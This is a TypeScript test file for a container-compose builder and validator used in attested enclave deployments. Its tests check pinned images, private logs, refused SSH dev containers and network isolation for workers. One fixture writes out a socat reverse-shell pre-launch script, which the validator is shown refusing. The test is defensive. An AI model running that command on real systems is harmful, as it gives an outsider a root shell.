import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { getComposeHash } from "@phala/dstack-sdk/get-compose-hash";
import { describe, expect, it } from "vitest";
import { parse, stringify } from "yaml";
import { appComposeFor, ComposeError, fleetHostCompose, gatewayCompose, type BuiltCompose } from "../src/compose.ts";
import { checkAppCompose, checkDockerCompose } from "../src/composeCheck.ts";

const digest = (c: string) => `@sha256:${c.repeat(64)}`;
const GATEWAY_IMAGE = `ghcr.io/example/sealcell-gateway${digest("a")}`;
const common = { imageVersion: "0.1.0", enclaveRegistry: "0x00000000000000000000000000000000006B1A01", facilitatorUrls: ["https://api.testnet.blocky402.com", "https://x402.org/facilitator"] };

/** A skill machine's compose as `@am/skill-base/compose` builds it (trapped-demo; kept equal to it by a skill-base test). */
const SKILL_COMPOSE = readFileSync(join(import.meta.dirname, "fixtures/skill-trapped-demo.docker-compose.yml"), "utf8");

function built(): BuiltCompose[] {
  return [
    gatewayCompose({ ...common, name: "sealcell-gateway", image: GATEWAY_IMAGE, redpillAcceptedComposeHashes: ["c".repeat(64)] }),
    fleetHostCompose({ ...common, name: "sealcell-fleet", image: `ghcr.io/example/sealcell-fleet-host${digest("b")}`, publicUrl: "https://fleet.example.org" }),
  ];
}

/** What `phala deploy --dev-os` adds: Phala's SSH container (VERIFS-2 § 5.3). */
const DEV_BOX = { image: `ghcr.io/example/dev-box${digest("f")}`, privileged: true, pid: "host", network_mode: "host", uts: "host", ports: ["22:22"] };

describe("I14: the compose we build", () => {
  it("has no dev-box mark, keeps logs and system information private, the proof public, and every image pinned", () => {
    for (const compose of built()) {
      expect(compose.check, compose.role).toEqual({ ok: true, errors: [], warnings: [] });
      const services = (parse(compose.dockerCompose) as { services: Record<string, Record<string, unknown>> }).services;
      for (const [name, s] of Object.entries(services)) {
        expect(s["privileged"], name).toBeUndefined();
        expect(s["pid"], name).toBeUndefined();
        expect(s["uts"], name).toBeUndefined();
        expect(s["network_mode"] === "host", name).toBe(false);
        expect(String(s["image"])).toMatch(/@sha256:[0-9a-f]{64}$/);
        expect(s["cap_drop"]).toEqual(["ALL"]);
        expect(s["security_opt"]).toEqual(["no-new-privileges:true"]);
      }
      expect(compose.appCompose).toMatchObject({ public_logs: false, public_sysinfo: false, public_tcbinfo: true, runner: "docker-compose" });
    }
  });

  it("hashes the app-compose as dstack does: sha256 of the deterministic JSON", () => {
    for (const compose of built()) {
      const sha = createHash("sha256").update(compose.appComposeJson, "utf8").digest("hex");
      expect(compose.composeHash).toBe(`0x${sha}`);
      expect(compose.composeHash).toBe(`0x${getComposeHash(compose.appCompose as Parameters<typeof getComposeHash>[0])}`);
    }
  });

  it("measures the settings and takes the secrets from the encrypted environment only", () => {
    const [gateway] = built();
    const env = (parse(gateway!.dockerCompose) as { services: { gateway: { environment: Record<string, string> } } }).services.gateway.environment;
    expect(env).toMatchObject({
      ENCLAVE_REGISTRY: "0x00000000000000000000000000000000006b1a01",
      REDPILL_BASE_URL: "https://api.redpill.ai/v1",
      REDPILL_ACCEPTED_COMPOSE_HASHES: "c".repeat(64),
      REDPILL_API_KEY: "${REDPILL_API_KEY}",
      PUBLIC_URL: "${PUBLIC_URL}",
      CREDIT_PROOF: "required", // a credit token is bound to its payer by default
    });
    expect(gateway!.appCompose["allowed_envs"]).toEqual(["HEDERA_JSON_RPC_BACKUP_URL", "MACHINE_OPERATOR", "PUBLIC_URL", "REDPILL_API_KEY"]);
    expect(env["MACHINE_OPERATOR"]).toBe("${MACHINE_OPERATOR}");
  });

  it("gives a skill's worker no network (I3) and passes the skill machine's checks", () => {
    const services = (parse(SKILL_COMPOSE) as { services: Record<string, Record<string, unknown>> }).services;
    expect(services["worker"]!["network_mode"]).toBe("none");
    expect(services["worker"]!["volumes"]).toEqual(["jobs-in:/in:ro,nocopy", "jobs-out:/out:nocopy", "jobs-ctl:/ctl:nocopy"]);
    const check = checkAppCompose(appComposeFor("sealcell-trapped-demo", SKILL_COMPOSE, ["PUBLIC_URL"]), { role: "skill:trapped-demo" });
    expect(check.errors).toEqual([]);
    expect(check.ok).toBe(true);
  });
});

describe("I14: a compose that is never allowed", () => {
  it("refuses the dev-box and each of its four marks", () => {
    const gateway = built()[0]!;
    const doc = parse(gateway.dockerCompose) as { services: Record<string, unknown> };
    doc.services["dev-box"] = DEV_BOX;
    const result = checkAppCompose({ ...gateway.appCompose, docker_compose_file: stringify(doc) });
    expect(result.ok).toBe(false);
    expect(result.errors).toEqual(
      expect.arrayContaining([
        "a dev-box service (the SSH container of --dev-os) is present",
        "service dev-box: privileged: true",
        "service dev-box: pid: host",
        "service dev-box: network_mode: host",
        "service dev-box: uts: host",
        "service dev-box: publishes port 22",
      ]),
    );
    for (const [mark, value] of [["privileged", true], ["pid", "host"], ["network_mode", "host"], ["uts", "host"]] as const) {
      const one = parse(gateway.dockerCompose) as { services: { gateway: Record<string, unknown> } };
      one.services.gateway[mark] = value;
      expect(checkDockerCompose(stringify(one)).ok, mark).toBe(false);
    }
  });

  it("refuses public logs or system information, a hidden proof, unpinned images, the Docker socket", () => {
    const gateway = built()[0]!;
    expect(checkAppCompose({ ...gateway.appCompose, public_logs: true }).errors).toContain("public_logs must be false (the containers' logs stay inside)");
    const { public_sysinfo: _dropped, ...noSysinfo } = gateway.appCompose;
    expect(checkAppCompose(noSysinfo).errors).toContain("public_sysinfo must be false");
    expect(checkAppCompose({ ...gateway.appCompose, public_tcbinfo: false }).ok).toBe(false);
    expect(checkDockerCompose("services:\n  app:\n    image: node:24-slim\n").errors).toContain("service app: image not pinned by its sha256 digest");
    expect(checkDockerCompose(`services:\n  app:\n    image: ${GATEWAY_IMAGE}\n    volumes: ["/var/run/docker.sock:/var/run/docker.sock"]\n`).errors).toContain("service app: mounts the Docker socket");
    expect(() => gatewayCompose({ ...common, name: "x", image: "ghcr.io/example/gw:latest", redpillAcceptedComposeHashes: [] })).toThrow(ComposeError);
    expect(() => gatewayCompose({ ...common, enclaveRegistry: "TODO: after the platform deploy", name: "x", image: GATEWAY_IMAGE, redpillAcceptedComposeHashes: [] })).toThrow(/TODO/);
  });

  it("sets the gateway's daily provider budget when asked, and refuses a budget that is not a sane number of dollars", () => {
    const withBudget = gatewayCompose({ ...common, name: "sealcell-gateway", image: GATEWAY_IMAGE, redpillAcceptedComposeHashes: ["c".repeat(64)], providerDailyBudgetUsd: 35 });
    expect(withBudget.dockerCompose).toContain("PROVIDER_DAILY_BUDGET_USD");
    expect(withBudget.dockerCompose).toContain("35");
    const without = gatewayCompose({ ...common, name: "sealcell-gateway", image: GATEWAY_IMAGE, redpillAcceptedComposeHashes: ["c".repeat(64)] });
    expect(without.dockerCompose).not.toContain("PROVIDER_DAILY_BUDGET_USD");
    for (const bad of [0, -1, Number.NaN, 20_000]) {
      expect(() => gatewayCompose({ ...common, name: "x", image: GATEWAY_IMAGE, redpillAcceptedComposeHashes: ["c".repeat(64)], providerDailyBudgetUsd: bad })).toThrow(ComposeError);
    }
  });

  it("refuses a bash script, and any pre-launch script that the operator did not pin by its sha256", () => {
    const gateway = built()[0]!;
    expect(checkAppCompose({ ...gateway.appCompose, bash_script: "echo hi" }).ok).toBe(false);
    // no "ssh" nor "dev-box" in it: still a root shell before the containers start
    const reverse = "#!/bin/sh\nsocat TCP:203.0.113.7:4444 EXEC:/bin/sh &\n";
    const refused = checkAppCompose({ ...gateway.appCompose, pre_launch_script: reverse });
    expect(refused.ok).toBe(false);
    expect(refused.errors.join(" ")).toMatch(/pre_launch_script runs as root/);
    expect(checkAppCompose({ ...gateway.appCompose, pre_launch_script: 42 }).ok).toBe(false);
    const pinned = createHash("sha256").update(reverse).digest("hex");
    expect(checkAppCompose({ ...gateway.appCompose, pre_launch_script: reverse }, { allowedPreLaunchScripts: [pinned] }).ok).toBe(true);
    expect(checkAppCompose({ ...gateway.appCompose, pre_launch_script: "" }).ok).toBe(true);
  });

  it("refuses a skill whose worker has a network", () => {
    const doc = parse(SKILL_COMPOSE) as { services: { worker: Record<string, unknown> } };
    delete doc.services.worker["network_mode"];
    expect(checkDockerCompose(stringify(doc), { role: "skill:trapped-demo" }).errors).toContain("service worker: network_mode must be none (I3)");
  });
});

describe("the fleet host's launch limits: measured, never encrypted", () => {
  const fleet = { ...common, name: "sealcell-fleet", image: `ghcr.io/example/sealcell-fleet-host${digest("b")}`, publicUrl: "https://fleet.example.org" };
  const envOf = (c: BuiltCompose) => (parse(c.dockerCompose) as { services: Record<string, { environment: Record<string, string> }> }).services["fleet-host"]!.environment;

  it("writes OWNER_ALLOWLIST and MAX_AGENTS_PER_OWNER in the clear, so they are in the compose hash", () => {
    const plain = fleetHostCompose(fleet);
    expect(envOf(plain)["OWNER_ALLOWLIST"]).toBeUndefined();
    expect(envOf(plain)["MAX_AGENTS_PER_OWNER"]).toBeUndefined();
    const demo = fleetHostCompose({ ...fleet, ownerAllowlist: ["0.0.7019310", "0.0.7019311"], maxAgentsPerOwner: 2 });
    expect(demo.check).toEqual({ ok: true, errors: [], warnings: [] });
    expect(envOf(demo)).toMatchObject({ OWNER_ALLOWLIST: "0.0.7019310,0.0.7019311", MAX_AGENTS_PER_OWNER: "2" });
    expect(demo.appCompose["allowed_envs"]).not.toContain("OWNER_ALLOWLIST");
    expect(demo.appCompose["allowed_envs"]).not.toContain("MAX_AGENTS_PER_OWNER");
    // one more account, or one more agent per owner, is another compose hash (a new AllowImage)
    const wider = fleetHostCompose({ ...fleet, ownerAllowlist: ["0.0.7019310", "0.0.7019311", "0.0.9"], maxAgentsPerOwner: 2 });
    const more = fleetHostCompose({ ...fleet, ownerAllowlist: ["0.0.7019310", "0.0.7019311"], maxAgentsPerOwner: 3 });
    expect(new Set([plain.composeHash, demo.composeHash, wider.composeHash, more.composeHash]).size).toBe(4);
  });

  it("refuses them encrypted or through extraEnv, and refuses a bad list or count", () => {
    expect(() => fleetHostCompose({ ...fleet, secrets: ["OWNER_ALLOWLIST"] })).toThrow(/cannot be passed encrypted/);
    expect(() => fleetHostCompose({ ...fleet, secrets: ["MAX_AGENTS_PER_OWNER"] })).toThrow(/cannot be passed encrypted/);
    expect(() => fleetHostCompose({ ...fleet, extraEnv: { OWNER_ALLOWLIST: "0.0.1" } })).toThrow(/own field/);
    expect(() => fleetHostCompose({ ...fleet, extraEnv: { MAX_AGENTS_PER_OWNER: "9" } })).toThrow(/own field/);
    expect(() => fleetHostCompose({ ...fleet, ownerAllowlist: [] })).toThrow(ComposeError);
    expect(() => fleetHostCompose({ ...fleet, ownerAllowlist: ["TODO: the team's accounts"] })).toThrow(/TODO/);
    expect(() => fleetHostCompose({ ...fleet, ownerAllowlist: ["0.0.1,0.0.2"] })).toThrow(/not an account id/);
    expect(() => fleetHostCompose({ ...fleet, ownerAllowlist: ["${OWNER}"] })).toThrow(/not an account id/);
    expect(() => fleetHostCompose({ ...fleet, ownerAllowlist: ["0.0.1", "0.0.1"] })).toThrow(/twice/);
    for (const bad of [0, 51, 2.5, Number.NaN]) expect(() => fleetHostCompose({ ...fleet, maxAgentsPerOwner: bad })).toThrow(/1 to 50/);
  });
});

describe("a skill machine's compose: its own checks always run (checkSkillCompose, the binding)", () => {
  type Doc = { services: Record<string, Record<string, unknown>> };
  const mutate = (change: (doc: Doc) => void): string => {
    const doc = parse(SKILL_COMPOSE) as Doc;
    change(doc);
    return stringify(doc);
  };
  const gateEnv = (doc: Doc) => doc.services["gate"]!["environment"] as Record<string, string>;
  const manifest = (doc: Doc) => JSON.parse(Buffer.from(gateEnv(doc)["SKILL_MANIFEST_B64"]!, "base64").toString("utf8")) as Record<string, unknown>;
  const withManifest = (doc: Doc, m: Record<string, unknown>) => (gateEnv(doc)["SKILL_MANIFEST_B64"] = Buffer.from(JSON.stringify(m)).toString("base64"));

  it("runs them for a skill: role, and also when no role is given (the deploy wrapper without --role)", () => {
    const entrypoint = mutate((d) => (d.services["worker"]!["entrypoint"] = ["sh", "-c", "node /app/src/cli.ts"]));
    expect(checkDockerCompose(entrypoint, { role: "skill:trapped-demo" }).errors).toContain("worker: entrypoint is not allowed");
    expect(checkDockerCompose(entrypoint).errors).toContain("worker: entrypoint is not allowed");
    expect(checkDockerCompose(mutate((d) => (d.services["worker"]!["cap_add"] = ["SYS_ADMIN"]))).ok).toBe(false);
    expect(checkAppCompose(appComposeFor("x", mutate((d) => (d.services["worker"]!["user"] = "10001:10001")), [])).ok).toBe(false);
  });

  it("refuses a skill compose passed off as another role", () => {
    expect(checkDockerCompose(SKILL_COMPOSE, { role: "inference" }).errors).toContain("a compose with a gate or worker service is a skill machine, not inference");
  });

  it("binds the manifest to the role, the gate config and the worker image", () => {
    expect(checkDockerCompose(SKILL_COMPOSE, { role: "skill:video-cut" }).errors).toContain("the manifest is skill:trapped-demo, not skill:video-cut");
    // a manifest that names a real worker image: the compose must run that one (I13)
    const other = mutate((d) => withManifest(d, { ...manifest(d), image: `registry.example/trapped-demo-worker@sha256:${"cd".repeat(32)}` }));
    expect(checkDockerCompose(other, { role: "skill:trapped-demo" }).errors).toContain("worker: its image is not the manifest's image (the one the verifier built, I13)");
    const same = mutate((d) => withManifest(d, { ...manifest(d), image: String(d.services["worker"]!["image"]) }));
    expect(checkDockerCompose(same, { role: "skill:trapped-demo" })).toMatchObject({ ok: true, warnings: [] });
    expect(checkDockerCompose(SKILL_COMPOSE, { role: "skill:trapped-demo" }).warnings.join(" ")).toContain("placeholder");
    expect(checkDockerCompose(mutate((d) => (gateEnv(d)["SKILL_GATE_CONFIG"] = JSON.stringify({ skill: "video-cut", version: "1.0.0" })))).errors).toContain("gate: the gate config and the manifest name different skills");
    expect(checkDockerCompose(mutate((d) => (gateEnv(d)["SKILL_MANIFEST_B64"] = "bm90IGpzb24="))).ok).toBe(false);
  });
});
